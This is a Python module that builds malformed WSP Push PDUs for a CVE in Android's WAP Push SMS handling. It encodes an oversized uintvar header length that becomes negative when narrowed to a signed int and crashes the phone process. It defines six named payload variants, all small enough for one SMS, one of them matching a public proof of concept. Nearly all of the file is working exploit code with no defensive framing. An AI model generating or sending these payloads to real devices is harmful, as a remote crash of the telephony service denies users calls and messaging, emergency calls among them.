"""CVE-2026-58882 — WSP Push PDU construction.

Framing consumed by WapPushOverSms.decodeWapPdu():
    [0] transaction id
    [1] PDU type (0x06 = Push)
    [2..] WSP uintvar header length   <-- narrowed to signed int, no range check
    [n]  trailing byte(s)

0x80000000 as a 5-byte uintvar -> (int) -2147483648 -> new byte[negative]
-> NegativeArraySizeException -> com.android.phone dies.
"""

WAP_PUSH_PORT = 2948        # 0x0B84
PDU_TYPE_PUSH = 0x06


def uintvar(value, max_bytes=5):
    """WSP uintvar: 7 data bits per octet, MSB = continuation."""
    if value < 0:
        raise ValueError("uintvar is unsigned")
    chunks = [value & 0x7F]
    value >>= 7
    while value:
        chunks.append((value & 0x7F) | 0x80)
        value >>= 7
    if len(chunks) > max_bytes:
        raise ValueError(f"uintvar too large for {max_bytes} octets")
    chunks.reverse()
    return bytes(chunks)


def wap_push(header_length=0x80000000, transaction_id=0x01,
             pdu_type=PDU_TYPE_PUSH, tail=b"\xbe"):
    """Build the malformed WSP Push PDU."""
    return bytes([transaction_id & 0xFF, pdu_type & 0xFF]) \
        + uintvar(header_length) + bytes(tail)


# Named variants. All are <= 140 octets so they fit one SMS.
VARIANTS = {
    # 8-byte canonical trigger (matches the public PoC byte string)
    "classic": wap_push(),
    # transaction id 0 — some stacks key session state on it
    "txn0": wap_push(transaction_id=0x00),
    # 0xFFFFFFFF -> also negative after narrowing (-1)
    "wrap32": wap_push(header_length=0xFFFFFFFF),
    # 0x80000001 -> -2147483647
    "wrap32p1": wap_push(header_length=0x80000001),
    # extra WSP content-type octet before the trailing byte (9 bytes)
    "ct": wap_push(tail=b"\x03\xbe"),
    # transaction id 0x06 layout (the earlier draft byte string)
    "txn6": wap_push(transaction_id=0x06, pdu_type=0x00, tail=b"\x03\x2d"),
}

DEFAULT_VARIANT = "classic"


def get(name):
    try:
        return VARIANTS[name]
    except KeyError:
        raise KeyError(f"unknown variant {name!r}; have: {', '.join(VARIANTS)}")


def describe(name):
    p = get(name)
    return f"{name:<9} {len(p):>2} octets  {p.hex(' ').upper()}"